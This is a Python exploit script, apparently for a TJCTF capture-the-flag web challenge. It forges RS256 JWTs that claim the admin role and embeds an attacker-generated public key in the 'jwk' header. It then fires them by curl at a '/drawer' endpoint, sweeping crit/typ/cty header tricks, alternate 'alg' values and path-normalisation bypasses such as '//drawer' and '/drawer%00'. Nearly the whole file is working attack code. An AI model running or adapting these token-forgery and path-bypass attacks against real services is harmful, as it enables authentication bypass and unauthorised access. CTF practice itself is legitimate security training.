#!/usr/bin/env python3
"""More JWT header manipulation tricks."""
import base64, json, subprocess, sys
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    if isinstance(d, str): d = d.encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-d6fc0e93998cc49e.tjc.tf'

def sign(header, payload):
    h_b64 = b64url(header); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

def test(token, label, path='/drawer'):
    r = subprocess.run(['curl','-sL','-m','10','-w','\n%{http_code}', f'{URL}{path}','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=15)
    parts = r.stdout.rsplit('\n',1)
    body, code = parts[0], parts[1] if len(parts)>1 else 'X'
    if 'tjctf{' in body: print(f'[{label}] *** FLAG *** {body[:1500]}'); return True
    msg = 'REJ' if 'rejected' in body else 'ROLE' if 'stays shut' in body else 'NOBADGE' if 'badge is required' in body else f'NEW({body[:300]})'
    print(f'[{label}] {code} {msg}')
    return False

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X","name":"X","role":"admin",
        "iat":1779007434,"nbf":1779007434,"exp":1799999999}

print('== crit header ==')
for crit_test in [
    ('crit-alg', {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk,'crit':['alg']}),
    ('crit-empty', {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk,'crit':[]}),
    ('crit-fake', {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk,'crit':['xxx'],'xxx':'val'}),
    ('typ-other', {'alg':'RS256','typ':'OTHER','kid':'front-desk-2026','jwk':jwk}),
    ('typ-none', {'alg':'RS256','kid':'front-desk-2026','jwk':jwk}),
    ('cty-jwt', {'alg':'RS256','typ':'JWT','cty':'JWT','kid':'front-desk-2026','jwk':jwk}),
    ('extra-x5t', {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk,'x5t':'aaaa'}),
    ('multi-jwk', {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk,'jwks':{'keys':[jwk]}}),
    # Nested JWT
    ('cty-nested', {'alg':'RS256','typ':'JWT','cty':'JWT','kid':'front-desk-2026','jwk':jwk}),
]:
    if test(sign(crit_test[1], base), crit_test[0]):
        sys.exit(0)

print('\n== Unknown alg ==')
for alg in ['rs256','RS384','RS512','PS256','ES256','EdDSA','HS256','HMAC-SHA256','rs-256']:
    h = {'alg':alg,'typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    h_b64 = b64url(h); p_b64 = b64url(base)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    token = f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'
    test(token, f'alg={alg}')

print('\n== Bypass via PATH semantics ==')
# Maybe %2f or // works
for path in ['/drawer','//drawer','/drawer/','/drawer%00','/drawer%2e','/Drawer','/DRAWER','/drawer/index','/drawer.html','/drawer//']:
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    token = sign(h, base)
    test(token, f'path={path}', path=path)
